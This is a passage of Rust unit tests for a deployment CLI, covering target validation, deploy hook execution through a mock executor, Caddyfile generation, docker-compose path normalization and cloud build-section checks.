        cmd.save_deployment_lock(dir.path(), &result, false, false)
            .unwrap();

        // The lock is written (SSH recovery), but a failed deployment must not
        // steal the active target from the working local deployment.
        assert!(DeploymentLock::exists_for_target(dir.path(), "server"));
        assert_eq!(
            DeploymentLock::read_active_target(dir.path()).unwrap(),
            Some("local".to_string()),
            "failed deploy must not flip the active target"
        );
    }

    #[test]
    fn test_deploy_cloud_requires_provider() {
        // Cloud target but no cloud config
        let config = "name: test-app\napp:\n  type: static\n  path: .\ndeploy:\n  target: cloud\n";
        let dir = setup_local_project(&[("stacker.yml", config)]);
        let executor = MockExecutor::success();

        // This should fail at validation since no credentials exist
        let result = run_deploy(
            dir.path(),
            None,
            None,
            true,
            false,
            false,
            &executor,
            &RemoteDeployOverrides::default(),
            "runc",
        );
        assert!(result.is_err());
    }

    #[test]
    fn test_deploy_server_requires_host() {
        let config = "name: test-app\napp:\n  type: static\n  path: .\ndeploy:\n  target: server\n";
        let dir = setup_local_project(&[("stacker.yml", config)]);
        let executor = MockExecutor::success();
        let store = FileCredentialStore::new(dir.path().join("credentials.json"));
        let cred_manager = CredentialsManager::new(store);
        cred_manager
            .save(&StoredCredentials {
                access_token: "test-token".to_string(),
                refresh_token: None,
                token_type: "Bearer".to_string(),
                expires_at: chrono::Utc::now() + chrono::Duration::hours(1),
                email: Some("test@example.com".to_string()),
                server_url: Some("https://example.test".to_string()),
                org: None,
                domain: None,
            })
            .unwrap();

        let result = run_deploy_with_credentials_manager(
            dir.path(),
            None,
            None,
            None,
            true,
            false,
            false,
            &executor,
            &RemoteDeployOverrides::default(),
            "runc",
            &cred_manager,
            HookPolicy::default(),
            StepSelection::all(),
        );
        assert!(result.is_err());

        let err = format!("{}", result.unwrap_err());
        assert!(
            err.contains("host") || err.contains("Host") || err.contains("server"),
            "Expected server host error, got: {}",
            err
        );
    }

    #[test]
    fn test_deploy_missing_config_file() {
        let dir = TempDir::new().unwrap();
        let executor = MockExecutor::success();

        let result = run_deploy(
            dir.path(),
            None,
            None,
            true,
            false,
            false,
            &executor,
            &RemoteDeployOverrides::default(),
            "runc",
        );
        assert!(result.is_err());

        let err = format!("{}", result.unwrap_err());
        assert!(
            err.contains("not found") || err.contains("Configuration"),
            "Expected config not found error, got: {}",
            err
        );
    }

    #[test]
    fn test_deploy_custom_file_flag() {
        let dir = setup_local_project(&[
            ("index.html", "<h1>hello</h1>"),
            ("custom.yml", &minimal_config_yaml()),
        ]);
        let executor = MockExecutor::success();

        let result = run_deploy(
            dir.path(),
            Some("custom.yml"),
            Some("local"),
            true,
            false,
            false,
            &executor,
            &RemoteDeployOverrides::default(),
            "runc",
        );
        assert!(result.is_ok());
    }

    #[test]
    fn test_deploy_force_rebuild() {
        let dir = setup_local_project(&[
            ("index.html", "<h1>hello</h1>"),
            ("stacker.yml", &minimal_config_yaml()),
        ]);
        let executor = MockExecutor::success();

        // First deploy creates files
        let result = run_deploy(
            dir.path(),
            None,
            Some("local"),
            true,
            false,
            false,
            &executor,
            &RemoteDeployOverrides::default(),
            "runc",
        );
        assert!(result.is_ok());

        // Second deploy without force_rebuild should succeed (reuses existing files)
        let result2 = run_deploy(
            dir.path(),
            None,
            Some("local"),
            true,
            false,
            false,
            &executor,
            &RemoteDeployOverrides::default(),
            "runc",
        );
        assert!(result2.is_ok());

        // With force_rebuild should also succeed (regenerates files)
        let result3 = run_deploy(
            dir.path(),
            None,
            Some("local"),
            true,
            true,
            false,
            &executor,
            &RemoteDeployOverrides::default(),
            "runc",
        );
        assert!(result3.is_ok());
    }

    #[test]
    fn test_deploy_target_strategy_dispatch() {
        // Validate that strategy_for returns the right type
        let local = strategy_for(&DeployTarget::Local);
        let cloud = strategy_for(&DeployTarget::Cloud);
        let server = strategy_for(&DeployTarget::Server);

        // We can't check concrete types directly, but we can ensure
        // validation behavior matches expectations:
        let minimal_config = StackerConfig::from_str("name: test\napp:\n  type: static\n").unwrap();

        // Local always passes validation
        assert!(local.validate(&minimal_config).is_ok());
        // Cloud fails without cloud config
        assert!(cloud.validate(&minimal_config).is_err());
        // Server fails without server config
        assert!(server.validate(&minimal_config).is_err());
    }

    // BUGS.md #48: `--dry-run` certified a config the real deploy rejects —
    // the app.image requirement fired only in the real run, so a build-only
    // app previewed fine and then refused to deploy to every remote target.
    #[test]
    fn test_validate_requires_app_image_for_remote_targets() {
        let server_config = StackerConfig::from_str(
            "name: test\n\
             app:\n\
             \x20 type: node\n\
             \x20 dockerfile: Dockerfile\n\
             deploy:\n\
             \x20 target: server\n\
             \x20 server:\n\
             \x20   host: 203.0.113.9\n\
             \x20   user: root\n\
             \x20   port: 22\n",
        )
        .unwrap();
        let err = strategy_for(&DeployTarget::Server)
            .validate(&server_config)
            .expect_err("a build-only app cannot deploy to a server");
        assert!(err.to_string().contains("app.image"), "{err}");

        let cloud_config = StackerConfig::from_str(
            "name: test\n\
             app:\n\
             \x20 type: node\n\
             \x20 dockerfile: Dockerfile\n\
             deploy:\n\
             \x20 target: cloud\n\
             \x20 cloud:\n\
             \x20   provider: hetzner\n",
        )
        .unwrap();
        let err = strategy_for(&DeployTarget::Cloud)
            .validate(&cloud_config)
            .expect_err("a build-only app cannot deploy to the cloud");
        assert!(err.to_string().contains("app.image"), "{err}");
    }

    #[test]
    fn test_validate_accepts_an_image_app_for_remote_targets() {
        let config = StackerConfig::from_str(
            "name: test\n\
             app:\n\
             \x20 type: custom\n\
             \x20 image: ghcr.io/example/test:latest\n\
             deploy:\n\
             \x20 target: server\n\
             \x20 server:\n\
             \x20   host: 203.0.113.9\n",
        )
        .unwrap();
        strategy_for(&DeployTarget::Server)
            .validate(&config)
            .expect("an app with an image deploys");
    }

    #[test]
    fn test_deploy_hooks_dry_run_does_not_execute() {
        let config =
            "name: test-app\napp:\n  type: static\n  path: .\nhooks:\n  pre_build: ./build.sh\n  post_deploy: ./post.sh\n  on_failure: ./failure.sh\n";
        let dir = setup_local_project(&[("index.html", "<h1>hello</h1>"), ("stacker.yml", config)]);
        let executor = MockExecutor::success();

        // Dry-run should succeed (hooks noted but NOT executed — no scripts created)
        let result = run_deploy(
            dir.path(),
            None,
            Some("local"),
            true,
            false,
            false,
            &executor,
            &RemoteDeployOverrides::default(),
            "runc",
        );
        assert!(result.is_ok());
    }

    #[test]
    fn test_deploy_runs_pre_build_hook() {
        let config =
            "name: test-app\napp:\n  type: static\n  path: .\n  ports:\n    - \"8080\"\nhooks:\n  pre_build: ./build.sh\n";
        let dir = setup_local_project(&[
            ("index.html", "<h1>hello</h1>"),
            ("stacker.yml", config),
            (
                "build.sh",
                "#!/bin/sh\necho pre-build\necho done > done.txt",
            ),
        ]);
        let executor = MockExecutor::success();

        // Non-dry-run — hook should be executed
        let result = run_deploy(
            dir.path(),
            None,
            Some("local"),
            false,
            false,
            false,
            &executor,
            &RemoteDeployOverrides::default(),
            "runc",
        );
        assert!(result.is_ok());

        // Verify the hook script was invoked through the executor
        let calls = executor.calls.lock().unwrap();
        let hook_calls: Vec<_> = calls.iter().filter(|(prog, _)| prog == "sh").collect();
        assert!(
            !hook_calls.is_empty(),
            "Expected at least one sh call for the hook"
        );
        assert!(
            hook_calls
                .iter()
                .any(|(_, args)| args.iter().any(|a| a.contains("build.sh"))),
            "Expected a sh call with build.sh in args"
        );
    }

    #[test]
    fn write_local_proxy_config_renders_caddyfile_from_domains() {
        // The synthesized caddy service mounts ./Caddyfile; for local/server
        // deploys the CLI must render it so the bind mount is a real file.
        let config = StackerConfig::from_str(
            "name: t\napp:\n  type: custom\n  image: app:1\nproxy:\n  type: caddy\n  domains:\n    - domain: a.example.com\n      ssl: \"off\"\n      upstream: app:80\n    - domain: b.example.com\n      ssl: auto\n      upstream: api:9000\n",
        )
        .unwrap();
        let dir = tempfile::tempdir().unwrap();
        write_local_proxy_config(&config, dir.path()).unwrap();
        let caddyfile = std::fs::read_to_string(dir.path().join("Caddyfile")).unwrap();
        assert!(
            caddyfile.contains("http://a.example.com {")
                && caddyfile.contains("reverse_proxy app:80"),
            "ssl:off site must use http:// scheme:\n{caddyfile}"
        );
        assert!(
            caddyfile.contains("b.example.com {") && caddyfile.contains("reverse_proxy api:9000"),
            "ssl:auto site must use the bare domain:\n{caddyfile}"
        );
    }

    #[test]
    fn write_local_proxy_config_noop_without_domains() {
        // No proxy.domains → nothing to render, no file written.
        let config = StackerConfig::from_str(
            "name: t\napp:\n  type: custom\n  image: app:1\nproxy:\n  type: caddy\n",
        )
        .unwrap();
        let dir = tempfile::tempdir().unwrap();
        write_local_proxy_config(&config, dir.path()).unwrap();
        assert!(!dir.path().join("Caddyfile").exists());
    }

    #[test]
    fn test_deploy_runs_post_deploy_hook_on_success() {
        let config =
            "name: test-app\napp:\n  type: static\n  path: .\n  ports:\n    - \"8080\"\nhooks:\n  post_deploy: ./post.sh\n";
        let dir = setup_local_project(&[
            ("index.html", "<h1>hello</h1>"),
            ("stacker.yml", config),
            ("post.sh", "#!/bin/sh\necho post-deploy"),
        ]);
        let executor = MockExecutor::success();

        let result = run_deploy(
            dir.path(),
            None,
            Some("local"),
            false,
            false,
            false,
            &executor,
            &RemoteDeployOverrides::default(),
            "runc",
        );
        assert!(result.is_ok());

        // Verify the hook script was invoked through the executor
        let calls = executor.calls.lock().unwrap();
        let hook_calls: Vec<_> = calls.iter().filter(|(prog, _)| prog == "sh").collect();
        assert!(
            !hook_calls.is_empty(),
            "Expected at least one sh call for post_deploy"
        );
        assert!(
            hook_calls
                .iter()
                .any(|(_, args)| args.iter().any(|a| a.contains("post.sh"))),
            "Expected a sh call with post.sh in args"
        );
    }

    #[test]
    fn test_deploy_hook_missing_script_fails() {
        let config =
            "name: test-app\napp:\n  type: static\n  path: .\nhooks:\n  pre_build: ./nonexistent.sh\n";
        let dir = setup_local_project(&[("index.html", "<h1>hello</h1>"), ("stacker.yml", config)]);
        let executor = MockExecutor::success();

        let result = run_deploy(
            dir.path(),
            None,
            Some("local"),
            false,
            false,
            false,
            &executor,
            &RemoteDeployOverrides::default(),
            "runc",
        );
        assert!(
            result.is_err(),
            "Deploy should fail when hook script is missing"
        );
        let err = result.unwrap_err();
        let err_str = format!("{}", err);
        assert!(
            err_str.contains("nonexistent.sh"),
            "Error should mention the missing script: {}",
            err_str
        );
    }

    #[test]
    fn test_fallback_hints_for_npm_ci_error() {
        let hints =
            fallback_troubleshooting_hints("failed to solve: /bin/sh -c npm ci --production");
        assert!(hints.iter().any(|h| h.contains("npm ci failed")));
    }

    #[test]
    fn test_compose_app_build_source_reads_context_and_dockerfile() {
        let dir = TempDir::new().unwrap();
        let compose_path = dir.path().join(".stacker").join("docker-compose.yml");
        std::fs::create_dir_all(compose_path.parent().unwrap()).unwrap();
        std::fs::write(
            &compose_path,
            "services:\n  app:\n    build:\n      context: ..\n      dockerfile: .stacker/Dockerfile\n",
        )
        .unwrap();

        let source = compose_app_build_source(&compose_path).unwrap();
        assert!(source.contains("context="));
        assert!(source.contains("dockerfile="));
        assert!(source.contains(".stacker/Dockerfile"));
    }

    #[test]
    fn test_build_troubleshoot_error_log_handles_missing_files() {
        let dir = TempDir::new().unwrap();
        let log = build_troubleshoot_error_log(dir.path(), "docker compose failed");
        assert!(log.contains("docker compose failed"));
        assert!(log.contains("(not found)"));
    }

    #[test]
    fn test_normalize_generated_compose_paths_fixes_stacker_context_and_version() {
        let dir = TempDir::new().unwrap();
        let stacker_dir = dir.path().join(".stacker");
        std::fs::create_dir_all(&stacker_dir).unwrap();

        let compose_path = stacker_dir.join("docker-compose.yml");
        let compose = r#"
version: "3.9"
services:
    app:
        build:
            context: .
            dockerfile: .stacker/Dockerfile
"#;
        std::fs::write(&compose_path, compose).unwrap();

        normalize_generated_compose_paths(&compose_path, DeployTarget::Local, None).unwrap();

        let normalized = std::fs::read_to_string(&compose_path).unwrap();
        assert!(!normalized.contains("version:"));
        assert!(normalized.contains("context: .."));
        assert!(normalized.contains("dockerfile: .stacker/Dockerfile"));
    }

    #[test]
    fn test_normalize_generated_compose_paths_adds_stacker_dockerfile_for_app_when_missing() {
        let dir = TempDir::new().unwrap();
        let stacker_dir = dir.path().join(".stacker");
        std::fs::create_dir_all(&stacker_dir).unwrap();

        let compose_path = stacker_dir.join("docker-compose.yml");
        let compose = r#"
services:
    app:
        build:
            context: .
"#;
        std::fs::write(&compose_path, compose).unwrap();

        normalize_generated_compose_paths(&compose_path, DeployTarget::Local, None).unwrap();

        let normalized = std::fs::read_to_string(&compose_path).unwrap();
        assert!(normalized.contains("context: .."));
        assert!(normalized.contains("dockerfile: .stacker/Dockerfile"));
    }

    /// Read `services.<name>.volumes` back out of a normalized compose file.
    fn normalized_volumes(compose_path: &Path, service: &str) -> Vec<String> {
        let doc: serde_yaml::Value =
            serde_yaml::from_str(&std::fs::read_to_string(compose_path).unwrap()).unwrap();
        doc["services"][service]["volumes"]
            .as_sequence()
            .map(|items| {
                items
                    .iter()
                    .map(|item| item.as_str().unwrap_or_default().to_string())
                    .collect()
            })
            .unwrap_or_default()
    }

    #[test]
    fn test_normalize_local_rewrites_relative_bind_sources_against_project_root() {
        let dir = TempDir::new().unwrap();
        let stacker_dir = dir.path().join(".stacker");
        std::fs::create_dir_all(&stacker_dir).unwrap();
        std::fs::write(dir.path().join("config.yml"), "hello: world\n").unwrap();

        let compose_path = stacker_dir.join("docker-compose.yml");
        let compose = r#"
services:
    app:
        image: nginx:alpine
        labels:
            my.stacker.scope: project
        volumes:
            - "./config.yml:/etc/nginx/conf.d/conf.yml:ro"
            - "./data:/data"
            - "pgdata:/var/lib/postgresql/data"
            - "/var/run/docker.sock:/var/run/docker.sock"
"#;
        std::fs::write(&compose_path, compose).unwrap();

        normalize_generated_compose_paths(&compose_path, DeployTarget::Local, None).unwrap();

        assert_eq!(
            normalized_volumes(&compose_path, "app"),
            vec![
                "../config.yml:/etc/nginx/conf.d/conf.yml:ro",
                "../data:/data",
                "pgdata:/var/lib/postgresql/data",
                "/var/run/docker.sock:/var/run/docker.sock",
            ]
        );
    }

    #[test]
    fn test_normalize_local_keeps_platform_scope_mounts_stacker_relative() {
        let dir = TempDir::new().unwrap();
        let stacker_dir = dir.path().join(".stacker");
        std::fs::create_dir_all(stacker_dir.join("nginx/conf.d")).unwrap();
        std::fs::write(stacker_dir.join("nginx/conf.d/stacker.conf"), "server {}\n").unwrap();

        let compose_path = stacker_dir.join("docker-compose.yml");
        let compose = r#"
services:
    nginx:
        image: nginx:alpine
        labels:
            my.stacker.scope: platform
        volumes:
            - "./nginx/conf.d:/etc/nginx/conf.d:ro"
"#;
        std::fs::write(&compose_path, compose).unwrap();

        normalize_generated_compose_paths(&compose_path, DeployTarget::Local, None).unwrap();

        assert_eq!(
            normalized_volumes(&compose_path, "nginx"),
            vec!["./nginx/conf.d:/etc/nginx/conf.d:ro"]
        );
    }

    #[test]
    fn test_normalize_local_uses_project_root_for_unlabeled_service_mounts() {
        let dir = TempDir::new().unwrap();
        let stacker_dir = dir.path().join(".stacker");
        std::fs::create_dir_all(&stacker_dir).unwrap();
        std::fs::write(dir.path().join("config.yaml"), "key: value\n").unwrap();

        let compose_path = stacker_dir.join("docker-compose.yml");
        let compose = r#"
services:
    app:
        image: nginx:alpine
        volumes:
            - "./config.yaml:/etc/config.yaml:ro"
            - type: bind
              source: ./config.yaml
              target: /etc/config.yaml
              read_only: true
"#;
        std::fs::write(&compose_path, compose).unwrap();

        normalize_generated_compose_paths(&compose_path, DeployTarget::Local, None).unwrap();

        let doc: serde_yaml::Value =
            serde_yaml::from_str(&std::fs::read_to_string(&compose_path).unwrap()).unwrap();
        let volumes = doc["services"]["app"]["volumes"].as_sequence().unwrap();
        assert_eq!(
            volumes[0].as_str().unwrap(),
            "../config.yaml:/etc/config.yaml:ro"
        );
        assert_eq!(volumes[1]["source"].as_str().unwrap(), "../config.yaml");
        assert_eq!(volumes[1]["target"].as_str().unwrap(), "/etc/config.yaml");
    }

    #[test]
    fn test_normalize_local_rewrites_env_file_against_project_root() {
        let dir = TempDir::new().unwrap();
        let stacker_dir = dir.path().join(".stacker");
        std::fs::create_dir_all(&stacker_dir).unwrap();
        std::fs::write(dir.path().join("secrets.env"), "TOKEN=1\n").unwrap();

        let compose_path = stacker_dir.join("docker-compose.yml");
        let compose = r#"
services:
    app:
        image: nginx:alpine
        env_file:
            - "./secrets.env"
"#;
        std::fs::write(&compose_path, compose).unwrap();

        normalize_generated_compose_paths(&compose_path, DeployTarget::Local, None).unwrap();

        let doc: serde_yaml::Value =
            serde_yaml::from_str(&std::fs::read_to_string(&compose_path).unwrap()).unwrap();
        let env_files = doc["services"]["app"]["env_file"].as_sequence().unwrap();
        assert_eq!(env_files[0].as_str().unwrap(), "../secrets.env");
    }

    #[test]
    fn test_normalize_cloud_and_server_revert_local_bind_rewrite() {
        let dir = TempDir::new().unwrap();
        let stacker_dir = dir.path().join(".stacker");
        std::fs::create_dir_all(&stacker_dir).unwrap();
        std::fs::write(dir.path().join("config.yml"), "hello: world\n").unwrap();

        for target in [DeployTarget::Server, DeployTarget::Cloud] {
            let compose_path = stacker_dir.join("docker-compose.yml");
            let compose = r#"
services:
    app:
        image: nginx:alpine
        volumes:
            - "../config.yml:/etc/nginx/conf.d/conf.yml:ro"
"#;
            std::fs::write(&compose_path, compose).unwrap();

            normalize_generated_compose_paths(&compose_path, target, None).unwrap();

            assert_eq!(
                normalized_volumes(&compose_path, "app"),
                vec!["./config.yml:/etc/nginx/conf.d/conf.yml:ro"]
            );
        }
    }

    #[test]
    fn test_normalize_local_bind_rewrite_is_idempotent() {
        let dir = TempDir::new().unwrap();
        let stacker_dir = dir.path().join(".stacker");
        std::fs::create_dir_all(&stacker_dir).unwrap();
        std::fs::write(dir.path().join("config.yml"), "hello: world\n").unwrap();

        let compose_path = stacker_dir.join("docker-compose.yml");
        let compose = r#"
services:
    app:
        image: nginx:alpine
        volumes:
            - "./config.yml:/etc/conf.yml:ro"
"#;
        std::fs::write(&compose_path, compose).unwrap();

        normalize_generated_compose_paths(&compose_path, DeployTarget::Local, None).unwrap();
        let first = std::fs::read_to_string(&compose_path).unwrap();
        normalize_generated_compose_paths(&compose_path, DeployTarget::Local, None).unwrap();
        let second = std::fs::read_to_string(&compose_path).unwrap();

        assert_eq!(first, second);
        assert_eq!(
            normalized_volumes(&compose_path, "app"),
            vec!["../config.yml:/etc/conf.yml:ro"]
        );
    }

    /// Read `services.<name>.build` back out of a normalized compose file.
    fn normalized_build(compose_path: &Path, service: &str) -> (String, Option<String>) {
        let doc: serde_yaml::Value =
            serde_yaml::from_str(&std::fs::read_to_string(compose_path).unwrap()).unwrap();
        let build = &doc["services"][service]["build"];
        let context = build["context"].as_str().unwrap_or_default().to_string();
        let dockerfile = build["dockerfile"].as_str().map(str::to_string);
        (context, dockerfile)
    }

    #[test]
    fn test_normalize_local_keeps_explicit_app_dockerfile() {
        // `app.dockerfile: Dockerfile` used to be rewritten to
        // `.stacker/Dockerfile`, which the generator never writes when
        // `app.dockerfile` is set — the local build then failed with
        // `open .stacker/Dockerfile: no such file or directory`.
        let dir = TempDir::new().unwrap();
        let stacker_dir = dir.path().join(".stacker");
        std::fs::create_dir_all(&stacker_dir).unwrap();
        std::fs::write(dir.path().join("Dockerfile"), "FROM nginx:alpine\n").unwrap();

        let compose_path = stacker_dir.join("docker-compose.yml");
        let compose = r#"
services:
    app:
        build:
            context: .
            dockerfile: Dockerfile
"#;
        std::fs::write(&compose_path, compose).unwrap();

        normalize_generated_compose_paths(
            &compose_path,
            DeployTarget::Local,
            Some(Path::new("Dockerfile")),
        )
        .unwrap();

        assert_eq!(
            normalized_build(&compose_path, "app"),
            ("..".to_string(), Some("Dockerfile".to_string()))
        );
    }

    #[test]
    fn test_normalize_local_repairs_stacker_dockerfile_pointing_at_missing_file() {
        // A compose normalized by an earlier version keeps pointing at
        // `.stacker/Dockerfile` even after `app.dockerfile` is set — the
        // rewrite heals it back to the configured path.
        let dir = TempDir::new().unwrap();
        let stacker_dir = dir.path().join(".stacker");
        std::fs::create_dir_all(&stacker_dir).unwrap();
        std::fs::write(dir.path().join("Dockerfile"), "FROM nginx:alpine\n").unwrap();

        let compose_path = stacker_dir.join("docker-compose.yml");
        let compose = r#"
services:
    app:
        build:
            context: ..
            dockerfile: .stacker/Dockerfile
"#;
        std::fs::write(&compose_path, compose).unwrap();

        normalize_generated_compose_paths(
            &compose_path,
            DeployTarget::Local,
            Some(Path::new("Dockerfile")),
        )
        .unwrap();

        assert_eq!(
            normalized_build(&compose_path, "app"),
            ("..".to_string(), Some("Dockerfile".to_string()))
        );
    }

    #[test]
    fn test_normalize_local_points_build_at_generated_stacker_dockerfile() {
        let dir = TempDir::new().unwrap();
        let stacker_dir = dir.path().join(".stacker");
        std::fs::create_dir_all(&stacker_dir).unwrap();

        let compose_path = stacker_dir.join("docker-compose.yml");

        // Root context (the default `app.path: .`).
        std::fs::write(
            &compose_path,
            "services:\n  app:\n    build:\n      context: .\n",
        )
        .unwrap();
        normalize_generated_compose_paths(&compose_path, DeployTarget::Local, None).unwrap();
        assert_eq!(
            normalized_build(&compose_path, "app"),
            ("..".to_string(), Some(".stacker/Dockerfile".to_string()))
        );

        // Nested `app.path`: Compose resolves `dockerfile:` against the
        // context, so the generated file needs one `../` per path segment.
        std::fs::write(
            &compose_path,
            "services:\n  app:\n    build:\n      context: ./backend\n",
        )
        .unwrap();
        normalize_generated_compose_paths(&compose_path, DeployTarget::Local, None).unwrap();
        assert_eq!(
            normalized_build(&compose_path, "app"),
            (
                "../backend".to_string(),
                Some("../.stacker/Dockerfile".to_string())
            )
        );

        // Already normalized by a previous run: only the missing dockerfile
        // reference is completed, the context stays as-is.
        std::fs::write(
            &compose_path,
            "services:\n  app:\n    build:\n      context: ..\n",
        )
        .unwrap();
        normalize_generated_compose_paths(&compose_path, DeployTarget::Local, None).unwrap();
        assert_eq!(
            normalized_build(&compose_path, "app"),
            ("..".to_string(), Some(".stacker/Dockerfile".to_string()))
        );
    }

    #[test]
    fn test_normalize_leaves_absolute_build_context_alone() {
        let dir = TempDir::new().unwrap();
        let stacker_dir = dir.path().join(".stacker");
        std::fs::create_dir_all(&stacker_dir).unwrap();

        let compose_path = stacker_dir.join("docker-compose.yml");
        let compose = r#"
services:
    app:
        build:
            context: /srv/app
"#;
        std::fs::write(&compose_path, compose).unwrap();

        normalize_generated_compose_paths(&compose_path, DeployTarget::Local, None).unwrap();

        assert_eq!(
            normalized_build(&compose_path, "app"),
            ("/srv/app".to_string(), None)
        );
    }

    #[test]
    fn test_validate_compose_for_deploy_allows_unique_published_ports() {
        let dir = TempDir::new().unwrap();
        let compose_path = dir.path().join("docker-compose.yml");
        let compose = r#"
services:
  web:
    image: nginx:latest
    ports:
      - "80:80"
  api:
    image: ghcr.io/example/api:latest
    ports:
      - published: 8080
        target: 8080
"#;
        std::fs::write(&compose_path, compose).unwrap();

        validate_compose_for_deploy(&compose_path).unwrap();
    }

    #[test]
    fn test_validate_compose_for_deploy_rejects_duplicate_published_ports() {
        let dir = TempDir::new().unwrap();
        let compose_path = dir.path().join("docker-compose.yml");
        let compose = r#"
services:
  nginx-proxy-manager:
    image: jc21/nginx-proxy-manager:latest
    ports:
      - "80:80"
      - "81:81"
      - "443:443"
  nginx_proxy_manager:
    image: jc21/nginx-proxy-manager:latest
    ports:
      - published: 80
        target: 80
      - published: 81
        target: 81
      - published: 443
        target: 443
"#;
        std::fs::write(&compose_path, compose).unwrap();

        let err = validate_compose_for_deploy(&compose_path).unwrap_err();
        let msg = err.to_string();
        assert!(msg.contains("conflicting published host ports"));
        assert!(msg.contains("port 80"));
        assert!(msg.contains("nginx-proxy-manager"));
        assert!(msg.contains("nginx_proxy_manager"));
    }

    /// The reported failure: the generated compose kept `build:` pointing at
    /// `.stacker/Dockerfile`, which the remote host never receives, so the
    /// Ansible play ran all 151 tasks and only then died on
    /// `resolve : lstat /home/trydirect/.stacker: no such file or directory`.
    #[test]
    fn test_reject_build_sections_for_cloud_rejects_generated_compose() {
        let dir = TempDir::new().unwrap();
        let compose_path = dir.path().join("docker-compose.yml");
        std::fs::write(
            &compose_path,
            "services:\n  app:\n    build:\n      context: ..\n      dockerfile: .stacker/Dockerfile\n",
        )
        .unwrap();

        let err = reject_build_sections_for_cloud(
            &compose_path,
            DeployTarget::Cloud,
            false,
            "hermes-agent",
        )
        .unwrap_err();
        let msg = err.to_string();
        assert!(msg.contains("'app'"), "names the service: {msg}");
        // A generated compose must blame stacker.yml, not the file the user
        // never wrote a `build:` into.
        assert!(msg.contains("stacker.yml"), "points at stacker.yml: {msg}");
        assert!(msg.contains("app.image"), "names the missing field: {msg}");
        assert!(
            msg.contains("your-org/hermes-agent:1.0.0"),
            "placeholder uses the project name: {msg}"
        );
        assert!(
            msg.contains("--target local"),
            "offers the target that actually builds from source: {msg}"
        );
    }

    #[test]
    fn test_reject_build_sections_for_cloud_points_at_user_supplied_compose() {
        let dir = TempDir::new().unwrap();
        let compose_path = dir.path().join("docker-compose.yml");
        std::fs::write(
            &compose_path,
            "services:\n  api:\n    build:\n      context: .\n",
        )
        .unwrap();

        let err =
            reject_build_sections_for_cloud(&compose_path, DeployTarget::Cloud, true, "my-proj")
                .unwrap_err();
        let msg = err.to_string();
        assert!(msg.contains("'api'"), "names the service: {msg}");
        assert!(
            msg.contains("docker-compose.yml"),
            "points at the compose file: {msg}"
        );
        assert!(
            !msg.contains("app.image is not set"),
            "must not blame stacker.yml for a hand-written compose: {msg}"
        );
        assert!(
            msg.contains("image: your-org/my-proj:1.0.0"),
            "shows the fix: {msg}"
        );
    }

    /// `image:` next to `build:` is still rejected: on a fresh host the image is
    /// absent locally, so compose tries to build it and hits the missing context.
    #[test]
    fn test_reject_build_sections_for_cloud_rejects_build_even_with_image() {
        let dir = TempDir::new().unwrap();
        let compose_path = dir.path().join("docker-compose.yml");
        std::fs::write(
            &compose_path,
            "services:\n  app:\n    image: example/app:latest\n    build:\n      context: .\n",
        )
        .unwrap();

        let err =
            reject_build_sections_for_cloud(&compose_path, DeployTarget::Cloud, true, "my-proj")
                .unwrap_err();
        let msg = err.to_string();
        assert!(
            msg.contains("example/app:latest"),
            "surfaces the image already declared: {msg}"
        );
    }

    /// A local deploy builds on this machine; a server deploy rsyncs the whole
    /// project and runs `--build` on the host. Both keep `build:` legal.
    #[test]
    fn test_reject_build_sections_for_cloud_allows_local_and_server() {
        let dir = TempDir::new().unwrap();
        let compose_path = dir.path().join("docker-compose.yml");
        std::fs::write(
            &compose_path,
            "services:\n  app:\n    build:\n      context: ..\n      dockerfile: .stacker/Dockerfile\n",
        )
        .unwrap();

        reject_build_sections_for_cloud(&compose_path, DeployTarget::Local, false, "p").unwrap();
        reject_build_sections_for_cloud(&compose_path, DeployTarget::Server, false, "p").unwrap();
    }

    #[test]
    fn test_reject_build_sections_for_cloud_allows_image_only_compose() {
        let dir = TempDir::new().unwrap();
        let compose_path = dir.path().join("docker-compose.yml");
        std::fs::write(
            &compose_path,
            "services:\n  app:\n    image: nousresearch/hermes-agent:latest\n",
        )
        .unwrap();

        reject_build_sections_for_cloud(&compose_path, DeployTarget::Cloud, false, "hermes-agent")
            .unwrap();
    }

    #[test]
    fn test_generated_compose_is_stale_when_config_is_newer() {
        let dir = TempDir::new().unwrap();
        let config_path = dir.path().join("stacker.yml");
        let compose_path = dir.path().join("docker-compose.yml");

        std::fs::write(&compose_path, "services: {}\n").unwrap();
        // Touch the config after the compose so its mtime is strictly newer.
        std::thread::sleep(std::time::Duration::from_millis(20));
        std::fs::write(&config_path, "name: demo\n").unwrap();

        assert!(generated_compose_is_stale(&config_path, &compose_path));
    }

    #[test]
    fn test_generated_compose_is_not_stale_when_compose_is_newer() {
        let dir = TempDir::new().unwrap();
        let config_path = dir.path().join("stacker.yml");
        let compose_path = dir.path().join("docker-compose.yml");

        std::fs::write(&config_path, "name: demo\n").unwrap();
        std::thread::sleep(std::time::Duration::from_millis(20));
        std::fs::write(&compose_path, "services: {}\n").unwrap();

        assert!(!generated_compose_is_stale(&config_path, &compose_path));
    }

    /// A missing file must not be read as "stale" — that would regenerate on
    /// every deploy, and on platforms without usable mtimes it would never stop.
    #[test]
    fn test_generated_compose_is_not_stale_when_a_file_is_missing() {
        let dir = TempDir::new().unwrap();
        let config_path = dir.path().join("stacker.yml");
        let compose_path = dir.path().join("docker-compose.yml");
        std::fs::write(&config_path, "name: demo\n").unwrap();

        assert!(!generated_compose_is_stale(&config_path, &compose_path));
        assert!(!generated_compose_is_stale(
            &dir.path().join("absent.yml"),
            &config_path
        ));
    }

    #[test]
    fn test_validate_compose_for_deploy_allows_include_only_compose() {
        let dir = TempDir::new().unwrap();
        let compose_path = dir.path().join("docker-compose.yml");
        let compose = r#"
include:
  - ../../postgres/docker/local/compose.yml
  - ../../website/docker/local/compose.yml
"#;
        std::fs::write(&compose_path, compose).unwrap();

        validate_compose_for_deploy(&compose_path).unwrap();
    }

    #[test]
    fn test_collect_compose_image_refs_follows_includes_and_skips_build_services() {
        let dir = TempDir::new().unwrap();
        let root_compose = dir.path().join("docker-compose.yml");
        let services_dir = dir.path().join("services");
        std::fs::create_dir_all(&services_dir).unwrap();
        let api_compose = services_dir.join("api.yml");
        let web_compose = services_dir.join("web.yml");

        std::fs::write(
            &root_compose,
            "include:\n  - services/api.yml\n  - services/web.yml\n",
        )
        .unwrap();
        std::fs::write(
            &api_compose,
            "services:\n  api:\n    image: optimum/syncopia-device-api:latest\n  worker:\n    image: ghcr.io/example/worker:latest\n",
        )
        .unwrap();
        std::fs::write(
            &web_compose,
            "services:\n  web:\n    build: .\n    image: optimum/syncopia-website:latest\n  proxy:\n    image: jc21/nginx-proxy-manager:latest\n",
        )
        .unwrap();

